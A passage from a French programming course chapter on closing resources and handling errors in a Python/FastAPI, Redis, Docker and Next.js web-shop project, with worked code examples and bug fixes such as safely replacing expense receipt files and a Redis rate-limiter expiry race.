Une session ouverte n'est pas une preuve d'identité : un ordinateur laissé allumé, un cookie volé. Si un clic suffisait à désactiver, l'intrus qui a volé la session supprimerait la protection, puis pourrait se reconnecter plus tard avec le seul mot de passe. Exiger les deux preuves au moment de désactiver, c'est le même principe que redemander le mot de passe avant de le changer.
</details>

---

# Intermède 8 — Fermer ce qu'on ouvre, traiter ce qui casse (D-035)

En Java, on apprend tôt le bloc `finally` : « ce code s'exécute **quoi qu'il arrive** ». Cet intermède part de cette idée et la suit dans tout le projet : Python, FastAPI, SQLAlchemy, Redis, Docker, Next.js et le shell. Il raconte aussi ce que la relecture a trouvé, dont **un vrai bug qui faisait perdre des pièces justificatives**.

Deux questions guident tout l'intermède :
1. **Ressources** : tout ce que j'ouvre (fichier, connexion, transaction, tampon, réponse HTTP) est-il rendu, **même si une exception survient au milieu** ?
2. **Erreurs** : quand quelque chose casse, qui le voit, que voit-il, et peut-on retrouver la cause ?

## 1. Qu'est-ce qu'une ressource ?

Une ressource, c'est quelque chose que le programme **emprunte** au système et qu'il doit **rendre** :

| Ressource | Si on oublie de la rendre |
|---|---|
| Fichier ouvert | Le système limite le nombre de fichiers ouverts par processus (souvent 1 024) ; au-delà, « Too many open files » |
| Connexion PostgreSQL | Le pool de SQLAlchemy en prête 5 (+10 en débordement) ; quand toutes sont prises, la requête suivante **attend**, puis échoue après 30 s |
| Transaction ouverte | Elle garde ses **verrous** : les autres requêtes sur les mêmes lignes attendent |
| Connexion HTTP (Next.js → API) | Elle n'est rendue au pool qu'une fois la réponse lue en entier ; sinon, de nouvelles connexions s'ouvrent jusqu'à saturation |
| Fichier temporaire, fichier orphelin | Le disque se remplit, lentement, sans que personne ne le remarque |

Le piège : le code « normal » rend presque toujours la ressource. C'est **le chemin d'erreur** qui l'oublie :

```python
f = open("rapport.csv")
donnees = f.read()      # ← si une exception survient ici…
f.close()               # ← …cette ligne n'est jamais exécutée
```

## 2. De Java à Python : `try`, `except`, `else`, `finally`

### Le même bloc dans les deux langages

```java
// Java
Connection c = pool.getConnection();
try {
    enregistrer(c);
} catch (SQLException e) {
    c.rollback();
    throw e;              // on relance : l'appelant doit savoir
} finally {
    c.close();            // exécuté dans TOUS les cas
}
```

```python
# Python : la dépendance get_db de core/database.py
session = SessionLocal()
try:
    yield session
except Exception:
    session.rollback()
    raise                 # « raise » seul relance l'exception en cours, intacte
finally:
    session.close()
```

| Java | Python | Remarque |
|---|---|---|
| `try { … }` | `try:` | |
| `catch (Type e)` | `except Type as e:` | plusieurs : `except (KeyError, ValueError):` |
| `throw e;` | `raise` | `raise` **seul** garde la pile d'appels d'origine |
| `finally { … }` | `finally:` | identique |
| — | `else:` | exécuté seulement si le `try` **n'a pas** levé d'exception |
| `throw new X("…", e)` | `raise X("…") from e` | chaîne la cause |

### L'ordre d'exécution, à connaître par cœur

```python
def essai(valeur):
    try:
        print("try")
        resultat = 10 / valeur
    except ZeroDivisionError:
        print("except")
        return "erreur"
    else:
        print("else")          # seulement si le try a réussi
        return resultat
    finally:
        print("finally")       # TOUJOURS, même après un return
```

- `essai(2)` affiche `try`, `else`, `finally`, puis renvoie `5.0`.
- `essai(0)` affiche `try`, `except`, `finally`, puis renvoie `"erreur"`.

Le `return` de `except` ou de `else` est **mis en attente** : `finally` s'exécute d'abord, puis la fonction renvoie la valeur. C'est exactement le comportement de Java.

**Pourquoi `else` ?** Pour que le `try` ne couvre que la ligne qui peut lever l'exception attendue. Dans l'exemple, une erreur dans le code de `else` ne serait **pas** prise pour une division par zéro.

### Deux pièges du `finally`

1. **Ne jamais faire `return` dans un `finally`** : il remplace l'exception en cours, qui disparaît sans laisser de trace. Java a le même défaut. Python 3.14 émet désormais un `SyntaxWarning` (PEP 765).
2. **Une exception levée dans `finally` remplace celle du `try`.** Python garde l'ancienne dans `__context__` et l'affiche (« During handling of the above exception, another exception occurred »), mais c'est la nouvelle qui remonte. Un `finally` doit donc faire peu de choses, et des choses sûres (`close()`, `unlink(missing_ok=True)`).

## 3. `with` : le *try-with-resources* de Python

Java 7 a ajouté le *try-with-resources*, pour ne plus écrire le `finally` à la main :

```java
try (BufferedReader r = Files.newBufferedReader(chemin)) {
    return r.readLine();
}   // r.close() est appelé automatiquement, même en cas d'exception
```

Python a `with` depuis 2006 :

```python
with open(chemin) as r:
    return r.readline()
# r.close() est appelé automatiquement, même en cas d'exception
```

### Ce que fait vraiment `with`

`with X as y:` équivaut à peu près à :

```python
gestionnaire = X
y = gestionnaire.__enter__()
try:
    ...                                     # le bloc
except BaseException as e:
    if not gestionnaire.__exit__(type(e), e, e.__traceback__):
        raise                               # __exit__ n'a pas « avalé » l'erreur
else:
    gestionnaire.__exit__(None, None, None)
```

Tout objet qui a `__enter__` et `__exit__` est un **gestionnaire de contexte** : fichiers, `Session` de SQLAlchemy, `io.BytesIO`, `pd.ExcelWriter`, verrous (`threading.Lock`), `TestClient`…

### Ce que le projet ferme maintenant avec `with`

| Où | Avant | Après |
|---|---|---|
| `catalogue/routes.py`, `erp/routes_gestion.py` (fichier envoyé) | `fichier.file.read(max + 1)` | `with fichier.file as flux: contenu = flux.read(max + 1)` |
| `erp/rapports.py` (export Excel) | `tampon = BytesIO()` jamais fermé | `with BytesIO() as tampon:` puis `with pd.ExcelWriter(tampon) as ecrivain:` |
| `auth/totp.py` (QR code) | `tampon = io.BytesIO()` | `with io.BytesIO() as tampon:` |
| `core/fichiers.py` (écriture atomique) | — | `with temporaire.open("wb") as flux:` |

`BytesIO` n'est « que » de la mémoire : le ramasse-miettes la rendrait tôt ou tard. On le ferme quand même, pour deux raisons :
- **la règle reste simple** : tout ce qui s'ouvre se ferme, sans se demander chaque fois « est-ce grave ? » ;
- **la libération devient immédiate**, au lieu de dépendre du ramasse-miettes : un export Excel de plusieurs mégaoctets ne reste pas en mémoire plus longtemps que nécessaire.

Dans `rapports.py`, `getvalue()` est appelé **à l'intérieur** du `with` : après la fermeture, lire le tampon lève `ValueError: I/O operation on closed file`.

### Écrire son propre gestionnaire : `@contextmanager`

Écrire une classe avec `__enter__` et `__exit__` est verbeux. Le module `contextlib` permet d'en faire un avec un **générateur** :

```python
import logging, time
from contextlib import contextmanager

journal = logging.getLogger(__name__)

@contextmanager
def chronometre(nom):
    debut = time.monotonic()
    try:
        yield                      # ← le bloc « with » s'exécute ici
    finally:
        journal.info("%s : %.3f s", nom, time.monotonic() - debut)

with chronometre("rapport Excel"):
    produire_rapport()
```

Le point clé : **si le bloc lève une exception, elle est relancée à l'endroit du `yield`** (Python appelle `generateur.throw(exception)`). D'où le `try/finally` autour du `yield` : sans lui, une exception sauterait la ligne du journal.

### Le même mécanisme dans FastAPI

Une dépendance FastAPI avec `yield` est un gestionnaire de contexte : `get_db` ci-dessus en est un. Quand la route lève une exception, FastAPI la relance **au `yield`** de `get_db`, qui peut alors annuler la transaction.

Avant D-035, `get_db` n'avait que `finally: session.close()`. Fermer une session annule bien une transaction en cours, mais **implicitement**. Le `rollback()` explicite rend l'intention lisible, et garantit que la connexion revient au pool **propre**.

Le `lifespan` de l'application, `cycle_de_vie` dans `main.py`, utilise la même forme, cette fois pour **toute la durée de vie de l'API** :

```python
@asynccontextmanager
async def cycle_de_vie(app: FastAPI):
    journal.info("Démarrage de %s %s (%s)", ...)
    try:
        yield                      # l'API sert des requêtes pendant des jours ici
    finally:
        engine.dispose()           # ferme les connexions PostgreSQL du pool
        client_redis.close()       # ferme les connexions Redis
        journal.info("Arrêt : connexions PostgreSQL et Redis fermées")
```

Sans lui, à l'arrêt, PostgreSQL voyait des connexions **coupées net**, sans au revoir, et les comptait encore un moment comme ouvertes.

## 4. La hiérarchie des exceptions : attraper étroit

### L'arbre

```
BaseException
├── KeyboardInterrupt        ← Ctrl+C
├── SystemExit               ← sys.exit()
├── GeneratorExit            ← un générateur qu'on ferme
└── Exception                ← tout le reste : les « erreurs » du programme
    ├── ArithmeticError → ZeroDivisionError
    ├── LookupError → KeyError, IndexError
    ├── OSError → FileNotFoundError, PermissionError, ConnectionError…
    ├── TypeError, ValueError…
    ├── redis.exceptions.RedisError → ConnectionError, TimeoutError…
    └── sqlalchemy.exc.SQLAlchemyError → OperationalError, IntegrityError…
```

C'est la même idée que Java (`Throwable` → `Error` / `Exception`), avec une différence : Python n'a **pas d'exceptions vérifiées**. Le compilateur ne vous oblige jamais à les traiter, d'où l'importance des règles qui suivent.

### Règle 1 : attraper la classe la plus précise

Le limiteur de requêtes, avant D-035 :

```python
try:
    nombre = self.client.incr(cle)
    ...
except Exception:
    return    # « Redis en panne : on laisse passer »
```

L'intention était bonne : si Redis tombe, la boutique doit continuer. Mais `except Exception` attrape **aussi les bugs**. Une faute de frappe (`self.client.incrr(cle)` → `AttributeError`), un mauvais type (`TypeError`) : le limiteur se désactivait **en silence**, pour toujours, et personne ne le voyait.

Après :

```python
from redis.exceptions import RedisError

try:
    nombre = _compter(self.client, cle, self.fenetre_secondes)
except RedisError as erreur:      # seulement une panne de Redis
    _panne(self.action, erreur)   # et on le DIT au journal
    return
```

Le test qui le garantit, `test_une_faute_de_programmation_n_est_pas_avalee`, donne au limiteur un faux client qui lève `TypeError` et vérifie que l'exception **remonte**.

Attention au nom : `redis.exceptions.ConnectionError` n'est **pas** le `ConnectionError` intégré de Python. Les faux clients des tests levaient d'abord le second, et `except RedisError` ne les attrapait plus : le test l'a montré tout de suite.

### Règle 2 : ne jamais avaler en silence

Un `except` qui ne relance pas doit **laisser une trace**. Sinon, le jour où ça arrive en production, il n'y a rien pour comprendre.

Il reste exactement quatre `except Exception` dans le backend, chacun justifié en commentaire :

| Où | Pourquoi large | Ce qu'il fait |
|---|---|---|
| `core/erreurs.py` (filet global) | Son rôle est justement d'attraper **tout** ce que personne n'a prévu | journal avec pile d'appels + 500 |
| `core/database.py` (`get_db`) | Quelle que soit l'erreur, la transaction doit être annulée | `rollback()` puis **`raise`** |
| `commandes/service.py` | Même raison, autour d'une opération en plusieurs étapes | `rollback()` puis **`raise`** |
| `systeme/routes.py` (sonde de santé) | Elle doit répondre « dégradé », jamais planter, quelle que soit la panne | journal (une fois par minute) + `"erreur"` dans la réponse |

### Règle 3 : `BaseException` seulement pour nettoyer puis relancer

```python
try:
    with temporaire.open("wb") as flux:
        flux.write(contenu)
        flux.flush()
        os.fsync(flux.fileno())
    os.replace(temporaire, chemin)
except BaseException:
    temporaire.unlink(missing_ok=True)   # même sur Ctrl+C ou arrêt du serveur
    raise                                # puis on relance, toujours
```

Attraper `BaseException` **sans** relancer empêcherait d'arrêter le programme avec Ctrl+C. Pour nettoyer puis relancer, c'est correct ; c'est d'ailleurs ce que fait `finally`, en plus court. On aurait pu écrire `finally:` ici, si le temporaire n'avait pas besoin d'être conservé en cas de succès (il est renommé, pas effacé).

### `raise`, `raise … from e`, `raise … from None`

```python
try:
    taux = TAUX[code]
except KeyError:
    raise ErreurCatalogue(f"Taux de TVA inconnu : {code}") from None
```

| Forme | Effet |
|---|---|
| `raise` | relance l'exception en cours, avec sa pile d'appels d'origine |
| `raise Nouvelle(…) from e` | la nouvelle exception porte la cause (`__cause__`) : « The above exception was the direct cause of… » |
| `raise Nouvelle(…) from None` | masque la cause : utile quand elle n'apprend rien (un `KeyError` interne devient une erreur métier claire) |

## 5. Trois catégories d'erreurs

Toutes les erreurs ne se traitent pas de la même façon. Le projet en distingue trois :

| | Métier (attendue) | Panne extérieure | Bug |
|---|---|---|---|
| Exemple | stock insuffisant, code faux | PostgreSQL injoignable | `KeyError` dans un service |
| Qui est « fautif » | personne : c'est une règle | l'infrastructure | le code |
| Que voit l'utilisateur | un message **utile** (« Plus que 2 en stock ») | « Réessayez dans un instant » (503) | « Erreur interne. Référence : 7F3A9C21 » (500) |
| Journal technique | rien | un avertissement | la **pile d'appels complète** |
| Traité où | dans le module, rattrapé par la route | `core/erreurs.py` | `core/erreurs.py`, middleware |

### Pourquoi ne jamais montrer le détail d'un bug

Un message d'exception peut contenir une requête SQL, un nom de table, un chemin de fichier sur le serveur, parfois une valeur sensible. C'est un **cadeau pour un attaquant**, et du charabia pour un client. L'API ne renvoie donc qu'un message générique, plus une **référence d'incident** :

```json
{ "detail": "Erreur interne du serveur. Référence de l'incident : 7F3A9C21", "reference": "7F3A9C21" }
```

Dans le journal, sous la même référence :

```
2026-12-21 09:12:03 ERROR    app.core.erreurs : Incident 7F3A9C21 : erreur inattendue sur GET /api/admin/kpi
Traceback (most recent call last):
  File "/app/app/modules/erp/kpi.py", line 88, in indicateurs
    ...
KeyError: 'marge'
```

Le client dit « 7F3A9C21 » au téléphone ; le développeur tape `docker compose logs backend | grep -A 30 7F3A9C21`. **Huit caractères hexadécimaux** : 4 milliards de valeurs, assez pour ne pas confondre deux incidents, assez court pour être dicté.

### Le filet : un middleware

```python
@app.middleware("http")
async def capturer_incidents(request: Request, suivant):
    try:
        return await suivant(request)          # toute la suite : routes, dépendances
    except Exception:
        reference = nouvelle_reference()
        journal.exception("Incident %s : erreur inattendue sur %s %s",
                          reference, request.method, request.url.path)
        return JSONResponse(status_code=500, content={...})
```

Un middleware **enveloppe** toutes les routes : c'est un `try/except` autour de l'application entière.

**L'ordre compte.** `erreurs.installer(app)` est appelé **avant** `add_middleware(CORSMiddleware, …)`. Starlette empile les middlewares : le dernier ajouté est le plus **extérieur**. CORS enveloppe donc le filet, et la réponse 500 reçoit les en-têtes CORS. Dans l'autre ordre, le navigateur refuserait de lire la réponse et le frontend ne verrait qu'une « erreur réseau », sans référence.

### Les pannes : `exception_handler`

```python
app.add_exception_handler(OperationalError, base_indisponible)   # → 503 + Retry-After: 5
app.add_exception_handler(IntegrityError, conflit_base)          # → 409
```

- `OperationalError` : la base ne répond pas, ou a coupé la connexion. Ce n'est pas un bug : on répond 503, avec `Retry-After`, qui dit au client quand réessayer.
- `IntegrityError` : la base a refusé une écriture (doublon, clé étrangère). Les modules attrapent eux-mêmes les cas qu'ils savent expliquer (« Cet e-mail a déjà un compte »). Arriver jusqu'ici signifie un cas non prévu. On répond 409 et non 500, car la base a fait **son** travail ; le nom de la contrainte va au journal, pour ajouter plus tard un message précis.

## 6. Le journal technique : `logging`

### Les bases

```python
import logging
journal = logging.getLogger(__name__)      # "app.core.limiteur" : on sait d'où vient la ligne

journal.debug("détail pour une enquête")
journal.info("Démarrage de %s", nom)
journal.warning("Redis indisponible : %s", raison)
journal.error("échec sans pile d'appels")
journal.exception("échec AVEC pile d'appels")   # niveau ERROR, à appeler dans un except
```

- **Pas de `print`** : `logging` ajoute l'heure, le niveau et le module, et le niveau se règle sans toucher au code (`JOURNAL_NIVEAU=DEBUG`).
- **Les arguments à part** (`"%s", valeur`), pas de f-string : le texte n'est construit que si la ligne est vraiment écrite. Un `journal.debug(f"…{gros_objet}…")` calculerait le texte même au niveau INFO, où il est jeté aussitôt.
- La sortie va sur **stdout** : Docker la récupère (`docker compose logs`), l'horodate et la fait tourner (3 × 10 Mo par service en production).

### Ne pas inonder le journal

Si Redis tombe, **chaque requête** rencontre la panne. Une ligne par requête, c'est des milliers de lignes identiques qui cachent tout le reste. `avertir_au_plus_toutes(60, journal, message, *arguments)` n'écrit la même ligne qu'**une fois par minute** :

```python
_derniers_signalements: dict[tuple[str, tuple[object, ...]], float] = {}

def avertir_au_plus_toutes(secondes, journal, message, *arguments):
    cle = (message, arguments)        # deux pannes différentes ont chacune leur ligne
    maintenant = time.monotonic()
    dernier = _derniers_signalements.get(cle)
    if dernier is None or maintenant - dernier >= secondes:
        _derniers_signalements[cle] = maintenant
        journal.warning(message, *arguments)
```

`time.monotonic()` et non `time.time()` : l'horloge murale peut **reculer** (réglage NTP, changement manuel) ; l'horloge monotone ne recule jamais, c'est celle qu'il faut pour mesurer des durées.

Le test `test_panne_signalee_au_journal_une_fois_par_minute` appelle le limiteur 50 fois avec Redis en panne et vérifie qu'il n'y a **qu'une** ligne.

### Journal technique ou journal d'audit ?

| | Journal d'audit (`journal_audit`, D-012) | Journal technique (`logging`) |
|---|---|---|
| Répond à | **qui** a fait **quoi** ? | **qu'est-ce qui** s'est mal passé ? |
| Lecteur | administrateur, comptable, contrôleur | développeur, hébergeur |
| Stockage | table PostgreSQL, en ajout seul, conservée | texte, tournant (les vieilles lignes disparaissent) |
| Exemple | « awa.sow a supprimé la dépense 42 » | « Incident 7F3A9C21 : KeyError dans kpi.py » |

### Le piège d'Alembic : des journaux désactivés en silence

En écrivant les tests, `caplog` (la fixture de pytest qui capture les journaux) ne voyait **rien** dans les tests qui utilisent la base, alors qu'il marchait ailleurs. L'enquête :

1. Les tests de base lancent les migrations Alembic au démarrage (fixture `base_de_test`).
2. `migrations/env.py` appelle `fileConfig(config.config_file_name)` pour configurer ses propres journaux depuis `alembic.ini`.
3. `logging.config.fileConfig` a un paramètre `disable_existing_loggers=True` **par défaut** : tous les loggers créés avant l'appel, dont `app.core.limiteur`, sont **désactivés**.

En production, le même phénomène existe dès qu'Alembic tourne dans le même processus que l'API. La correction tient en un argument :

```python
fileConfig(config.config_file_name, disable_existing_loggers=False)
```

Leçon : quand un outil ne montre « rien », vérifier d'abord que l'outil **peut** voir.

## 7. Le disque n'a pas de `rollback`

### Le bug trouvé

Une dépense peut avoir une pièce justificative (facture d'électricité, reçu). Voici l'ancien code de remplacement de la pièce, dans `erp/finances.py` :

```python
(racine / nom).write_bytes(contenu)          # 1. nouvelle pièce écrite
depense.piece_justificative = nom
db.flush()
if ancienne:
    (racine / ancienne).unlink(missing_ok=True)   # 2. ancienne pièce EFFACÉE
return depense
# 3. … plus tard, la route appelle db.commit()
```

Et le commentaire de la suppression d'une dépense disait : « au pire, un fichier orphelin, jamais une dépense qui pointe vers un fichier disparu ». C'était faux, car le `commit` vient **après**, dans la route. Si le `commit` échoue (base coupée, contrainte, arrêt du serveur) :
- PostgreSQL annule tout : la dépense pointe toujours vers l'**ancienne** pièce ;
- mais l'ancienne pièce a déjà été effacée du disque. **Elle est perdue pour de bon**, et la nouvelle est orpheline.

Pour une pièce comptable, qu'on doit pouvoir présenter en cas de contrôle, c'est grave.

### La règle : la base fait foi, le disque la suit

| Opération | Quand toucher au disque |
|---|---|
| Ajouter un fichier | l'écrire tout de suite, mais l'**effacer si la transaction est annulée** |
| Supprimer un fichier | l'effacer **seulement après** un commit réussi |

`core/fichiers.py` le fait avec deux fonctions :

```python
ecrire_atomiquement(racine / nom, contenu)
annuler_si_rollback(db, racine / nom)          # commit raté → la nouvelle pièce disparaît
...
if ancienne:
    effacer_apres_commit(db, racine / ancienne)  # effacée seulement si le commit réussit
```

### Comment : les événements de session SQLAlchemy

SQLAlchemy prévient quand une transaction se termine. On garde la liste des fichiers en attente dans `session.info`, un dictionnaire libre attaché à chaque session :

```python
@event.listens_for(Session, "after_commit")
def _apres_commit(session):
    session.info.pop(_SI_ANNULE, None)            # validés : ces fichiers restent
    _effacer(session.info.pop(_APRES_COMMIT, []))

@event.listens_for(Session, "after_transaction_end")
def _fin_de_transaction(session, transaction):
    if transaction.parent is not None:
        return                                    # fin d'un point de sauvegarde : rien n'est décidé
    session.info.pop(_APRES_COMMIT, None)         # pas de commit : on garde les anciens
    _effacer(session.info.pop(_SI_ANNULE, []))    # et on efface les nouveaux
```

Deux détails trouvés grâce aux tests :
- `after_soft_rollback` (premier choix) ne couvrait pas le cas où la session est **fermée sans commit ni rollback**. Or c'est ce qui arrive quand `get_db` ferme après une exception. `after_transaction_end` couvre tous les cas.
- Si aucune requête n'a encore été envoyée, SQLAlchemy n'a **pas encore ouvert** de transaction, et un `rollback()` ne déclenche aucun événement. `_transaction_ouverte(db)` en ouvre une si besoin.

### L'écriture atomique

`write_bytes` directement sur le nom final : si le serveur s'arrête au milieu, il reste une photo **à moitié écrite** sous son vrai nom, servie aux clients. La technique classique :

1. écrire dans un fichier **temporaire du même dossier** (`.photo.jpg.3f2a….tmp`) ;
2. `flush()` (vide le tampon de Python) puis `os.fsync()` (demande au système d'écrire **vraiment** sur le disque, pas seulement en mémoire cache) ;
3. `os.replace(temporaire, final)` : sur un même système de fichiers, le renommage est **atomique**. On voit l'ancien fichier ou le nouveau, jamais un mélange.

Le dossier doit être le même : entre deux disques, `os.replace` ne peut plus renommer, il échoue avec `OSError` (« Invalid cross-device link »).

### Ce que ce n'est pas

Ce n'est pas une vraie transaction à deux phases. Une coupure de courant **entre** le commit et l'effacement laisse un fichier de trop. C'est le compromis habituel : un fichier en trop ne fait rien perdre, alors qu'un fichier manquant fait perdre une donnée.

## 8. Deux commandes, une coupure : la course du limiteur Redis

Le limiteur compte les requêtes dans une clé Redis qui expire à la fin de la fenêtre :

```python
# avant
nombre = client.incr(cle)        # crée la clé à 1 si elle n'existe pas
if nombre == 1:
    client.expire(cle, 900)      # 15 minutes
```

Que se passe-t-il si le processus s'arrête **entre** `INCR` et `EXPIRE` (redémarrage, coupure réseau vers Redis) ? La clé existe, sans expiration. Elle ne disparaîtra **jamais**. Une fois la limite atteinte, l'adresse IP (ou, pour le compteur d'échecs de D-033, le **compte**) est bloquée **pour toujours**.

```python
# après
nombre = client.incr(cle)
client.expire(cle, 900, nx=True)   # à CHAQUE appel
```

`NX` (Redis 7) veut dire « seulement si la clé n'a **pas encore** d'expiration ». Donc :
- la fenêtre en cours n'est **jamais prolongée** (sinon un visiteur actif ne serait jamais débloqué) ;
- une clé restée sans expiration est **réparée** par la requête suivante.

Une autre solution serait un script Lua ou `MULTI/EXEC` (transaction Redis) : plus lourd, pour le même résultat ici.

Leçon générale : **deux opérations qui doivent aller ensemble peuvent être séparées par une panne**. Il faut soit les rendre atomiques, soit faire en sorte que la seconde se **répare** toute seule.

## 9. Docker : qui reçoit le signal d'arrêt ?

### Le constat

Le `lifespan` était écrit, testé… mais en développement, à l'arrêt du conteneur, la ligne « Arrêt : connexions PostgreSQL et Redis fermées » n'apparaissait **jamais**. Mesure :

| Commande du conteneur | Durée de `docker stop` | Lignes « Arrêt » |
|---|---|---|
| `sh -c "alembic upgrade head && uvicorn …"` | **10,1 s** | 0 |
| `sh -c "alembic upgrade head && exec uvicorn …"` | **0,6 s** | 1 |

### L'explication

1. `docker stop` envoie **SIGTERM** au processus n° 1 (PID 1) du conteneur, puis, au bout de 10 secondes, **SIGKILL**, qui tue sans prévenir.
2. Avec `sh -c "a && b"`, le PID 1 est `sh`, et uvicorn est son **enfant**. `sh` ne transmet pas SIGTERM à ses enfants. En plus, le PID 1 d'un conteneur ignore les signaux pour lesquels il n'a pas prévu de traitement.
3. Résultat : personne ne réagit, Docker attend 10 s, puis SIGKILL. Le `finally` du lifespan ne s'exécute jamais, et les requêtes en cours sont coupées net.

`exec uvicorn …` **remplace** le processus `sh` par uvicorn, qui devient le PID 1. Il reçoit SIGTERM, termine les requêtes en cours, exécute le `finally`, et s'arrête.

L'image de production avait déjà `exec` ; c'est la commande de développement qui l'avait perdu. Un `finally` ne protège que si le programme a **le droit de finir**.

## 10. Côté Next.js : TypeScript, `fetch` et pages d'erreur

### `try/finally` existe aussi en TypeScript

```ts
const verrou = await prendreVerrou();
try {
  await travailler();
} finally {
  verrou.liberer();       // même règle qu'en Java et en Python
}
```

### Un délai sur chaque appel

`fetch` n'a **pas de délai par défaut**. Si l'API se fige (requête SQL bloquée par un verrou), la page attend indéfiniment, et chaque visiteur suivant ajoute une connexion bloquée. Chaque appel a maintenant un délai :

```ts
export const DELAI_API = 10_000;

export function avecDelai(ms: number, signal?: AbortSignal | null): AbortSignal {
  const delai = AbortSignal.timeout(ms);
  return signal ? AbortSignal.any([delai, signal]) : delai;
}

fetch(url, { signal: avecDelai(DELAI_API, init.signal) });
```

`AbortSignal.any` combine deux raisons d'abandonner : le délai, **ou** une annulation demandée par l'appelant. Un délai dépassé lève une `DOMException` nommée `TimeoutError`. Pour les PDF et Excel, `relayerFichier` l'attrape et répond **504** avec un message lisible au lieu d'une page blanche.

### Lire ou libérer chaque corps de réponse

Dans Node.js, `fetch` est fourni par **undici**. Une connexion HTTP n'est rendue au pool qu'une fois le corps de la réponse **lu en entier** ou **annulé**. Un corps jamais lu garde la connexion jusqu'au passage du ramasse-miettes, c'est-à-dire n'importe quand. La documentation d'undici recommande donc de **toujours** consommer ou annuler le corps.

```ts
export async function libererCorps(reponse: Response): Promise<void> {
  try {
    await reponse.body?.cancel();
  } catch {
    // déjà lu ou déjà fermé : rien à libérer
  }
}
```

Le cas le plus courant, avant D-035 :

```ts
const reponse = await apiAdmin(`/api/admin/produits/${id}`, { method: "DELETE" });
if (!reponse.ok) return { erreur: await messageErreur(reponse) };   // corps lu ✓
return null;                                                          // corps JAMAIS lu ✗
```

Vingt-deux actions du back-office avaient cette forme (ou celle, voisine, `return reponse.ok ? null : …`). Elles appellent désormais `libererCorps(reponse)` sur le succès, ou passent par `apiAdminAction`, qui fait les deux d'un coup.

**Attention à `clone()`** : l'inscription clone la réponse pour lire le message d'erreur deux fois. Un clone, c'est **deux** corps ; chacun doit être lu ou annulé.

### `redirect()` fonctionne en levant une exception

```ts
// ✗ FAUX
try {
  const moi = await fetch(...);
  if (moi.ok) redirect("/compte");    // lève une exception spéciale (NEXT_REDIRECT)…
} catch {
  return { erreur: "Service indisponible" };   // …attrapée ici : la redirection est perdue
}
```

`redirect()` interrompt le rendu en levant une erreur que Next.js reconnaît. Un `catch` trop large l'avale, exactement comme un `except Exception` avale un bug. La règle du projet : **`redirect()` hors des `try/catch`**. On mémorise la décision dans une variable, on libère le corps, puis on redirige après le bloc. Si on ne peut pas faire autrement, `unstable_rethrow(erreur)` relance les erreurs internes de Next.js.

### Ne pas lire un corps énorme pour le refuser

Les routes `/mesure` et `/csp-rapport` lisaient le corps (`await request.text()`), **puis** vérifiaient sa taille. Un corps de 1 Go était donc chargé en mémoire avant d'être refusé. On vérifie maintenant d'abord l'en-tête `Content-Length`, qui annonce la taille. La vérification après lecture reste, car l'en-tête peut mentir ou manquer.

### Les pages d'erreur : `error.tsx`, `global-error.tsx`, `digest`

Un fichier `error.tsx` est un **périmètre d'erreur** (*error boundary*) : si une page de son dossier lève une exception, il s'affiche à sa place. C'est le `catch` de l'interface.

1. **Le `digest`.** En production, Next.js ne transmet **jamais** au navigateur le message d'une erreur levée côté serveur. Il envoie une empreinte, `error.digest`, que l'on retrouve dans le journal du serveur Next.js. C'est le même principe que la référence d'incident de l'API. `components/reference-erreur.tsx` l'affiche : « Référence à communiquer au support : 2152543723 ».
2. **`retry()` et non `reset()`.** `reset()` réaffiche le même rendu sans redemander les données au serveur : si l'API était en panne, on obtient… la même erreur. `retry()` (stable depuis Next.js 16.3) redemande la page au serveur. Vérifié en build de production : API arrêtée → page d'erreur ; API redémarrée → « Réessayer » charge la vraie page, sans recharger le navigateur.
3. **`global-error.tsx`.** Un `error.tsx` ne couvre pas le `layout.tsx` de son **propre** niveau. Une erreur dans le gabarit racine affichait la page 500 brute de Next.js. `app/global-error.tsx` la remplace. Il doit fournir ses propres `<html>`, `<body>` et styles, car il remplace tout le document.

`error` est typé `unknown` : une valeur levée côté client peut être n'importe quoi (une chaîne, un nombre). On vérifie avec `instanceof Error` avant de lire `.digest`.

![La page d'erreur avec sa référence, API arrêtée](assets/robustesse/erreur-reference.png)

## 10 bis. « fetch failed » : lire la cause (D-037)

Après D-036, le fondateur a vu cette erreur dans le serveur de développement :

```
⨯ TypeError: fetch failed
    at lireJson (src/lib/api.ts:81:19)
> 81 |   const reponse = await fetch(`${API_URL_SERVEUR}${chemin}`, …);
```

**Le message ne dit rien.** `fetch` lève `TypeError: fetch failed` pour **toute** panne réseau. La vraie raison est rangée dans la propriété **`cause`** de l'erreur, plus bas dans le journal :

```
  [cause]: Error: getaddrinfo ENOTFOUND backend
```

Méthode de lecture d'une pile d'erreur :
1. lire **toute** la trace, jusqu'au dernier `[cause]` : c'est souvent là qu'est la réponse ;
2. traduire le code système : `ENOTFOUND` = le nom `backend` ne correspond à aucune machine (conteneur arrêté ou absent) ; `ECONNREFUSED` = la machine existe mais rien n'écoute sur le port (API en train de démarrer ou plantée) ; `TimeoutError` = l'API est là mais ne répond pas à temps ;
3. remonter à la cause première : ici `docker compose ps` montrait l'API arrêtée, et `docker compose logs backend` donnait `ModuleNotFoundError: No module named 'segno'`, une image construite avant D-034. Solution : `docker compose up -d --build`.

**Ce qu'on a changé dans le code** pour que la prochaine personne n'ait pas à chercher :

```ts
export async function fetchApi(chemin: string, init: RequestInit = {}): Promise<Response> {
  const url = `${API_URL_SERVEUR}${chemin}`;
  try {
    return await fetch(url, { ...init, signal: init.signal ?? avecDelai(DELAI_API) });
  } catch (erreur) {
    // On garde l'erreur d'origine en cause, et on écrit un message qui dit POURQUOI
    throw new ErreurApi(503, `API injoignable (${url}) : ${raisonPanne(erreur)}`, { cause: erreur });
  }
}
```

C'est le `raise … from e` de Python (§4) : `new Error(message, { cause })` enveloppe une erreur technique dans une erreur **du domaine**, sans perdre l'originale. Le journal affiche maintenant :

```
Catalogue indisponible, pages affichées sans catalogue : API injoignable (http://backend:8000/api/categories) :
nom d'hôte introuvable (le conteneur backend est-il démarré ? docker compose ps)
```

Trois leçons de plus :
- **Une règle n'est appliquée que si on la vérifie.** D-035 annonçait « un délai partout » ; 8 appels gardaient `AbortSignal.timeout(5000)`. Un simple `grep -rn "AbortSignal.timeout" src` l'aurait montré. Une porte d'entrée unique (`fetchApi`) rend la règle **impossible à oublier**.
- **Trop de journal tue le journal.** Une panne écrivait 7 lignes rouges par page. On signale désormais le **changement d'état** (début de panne, puis retour) et non chaque échec. On n'utilise pas l'heure : `Date.now()` est interdit pendant le prérendu de Next.js, car l'heure serait figée dans la page en cache.
- **`warn` ou `error` ?** `error` = « quelqu'un doit corriger quelque chose dans le code » ; `warn` = « situation anormale mais prévue, le site s'en sort ». Le mode dégradé du catalogue est un `warn`.

Exercices :

